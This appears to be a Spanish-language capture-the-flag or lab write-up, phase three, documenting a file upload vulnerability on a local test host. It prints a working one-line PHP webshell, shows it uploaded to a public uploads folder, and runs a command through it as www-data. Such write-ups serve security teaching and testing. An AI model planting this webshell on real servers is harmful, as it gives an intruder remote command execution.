# Fase 3 — Acceso al sistema mediante File Upload Vulnerability (FLAG3)

---

## Objetivo

El objetivo de esta fase es obtener acceso al sistema operativo explotando una vulnerabilidad en la funcionalidad de subida de archivos de la aplicación web.

Esta vulnerabilidad permite subir archivos maliciosos y ejecutarlos en el servidor, logrando Remote Code Execution (RCE).

---

## Paso 1 — Identificación de funcionalidad vulnerable

Se accedió al endpoint de subida de archivos:

http://192.168.78.128/app/upload.html

La página permite a los usuarios subir imágenes de perfil.

No se observaron mecanismos de validación estrictos del tipo de archivo.

Esto sugiere una posible vulnerabilidad de File Upload.

---

### Evidencia

Screenshots:

- Screenshots/12_upload_page.png

---

## Paso 2 — Creación de webshell malicioso

Se creó un archivo PHP malicioso denominado:

shell.php

Contenido del archivo:

```php
<?php system($_GET['cmd']); ?>

---

## Paso 3 — Subida del archivo malicioso al servidor

Se utilizó la funcionalidad de subida de archivos disponible en el endpoint:

http://192.168.78.128/app/upload.html

Se seleccionó el archivo malicioso:

shell.php

y se procedió a subirlo mediante el formulario web.

El servidor respondió con el siguiente mensaje:

File uploaded successfully: shell.php

---

### Análisis técnico

Esto confirma que la aplicación no valida correctamente el tipo de archivo subido.

El servidor permite la subida de archivos PHP ejecutables, lo cual representa una vulnerabilidad crítica.

Esto permite a un atacante subir código malicioso y ejecutarlo en el servidor.

---

### Evidencia

Screenshots:

- Screenshots/13_shell_selected.png
- Screenshots/14_shell_uploaded_success.png

---

## Paso 4 — Localización del archivo subido

Después de la subida, se procedió a localizar el archivo en el servidor.

Se identificó que el archivo estaba accesible en:

http://192.168.78.128/app/uploads/shell.php

Esto confirma que el archivo fue almacenado en un directorio accesible públicamente.

Esto permite que el archivo pueda ser ejecutado remotamente.

---

## Paso 5 — Ejecución de comandos mediante la webshell

Se ejecutó el siguiente comando utilizando la webshell:

http://192.168.78.128/app/uploads/shell.php?cmd=id

El servidor respondió con:

uid=33(www-data) gid=33(www-data) groups=33(www-data)

---

### Explicación técnica

Esto confirma que el archivo subido está siendo ejecutado por el servidor web.

El usuario actual es:

www-data

Este es el usuario del servicio web Apache.

Esto confirma que el atacante puede ejecutar comandos en el sistema operativo.

Esto representa una vulnerabilidad de tipo:

Remote Code Execution (RCE)

---

### Evidencia

Screenshots:

- Screenshots/15_webshell_command_execution.png

---

## Impacto de seguridad

Esta vulnerabilidad permite a un atacante:

- ejecutar comandos en el sistema operativo
- acceder al sistema
- leer archivos sensibles
- modificar archivos
- comprometer completamente el servidor

Esto proporciona acceso inicial al sistema.

---
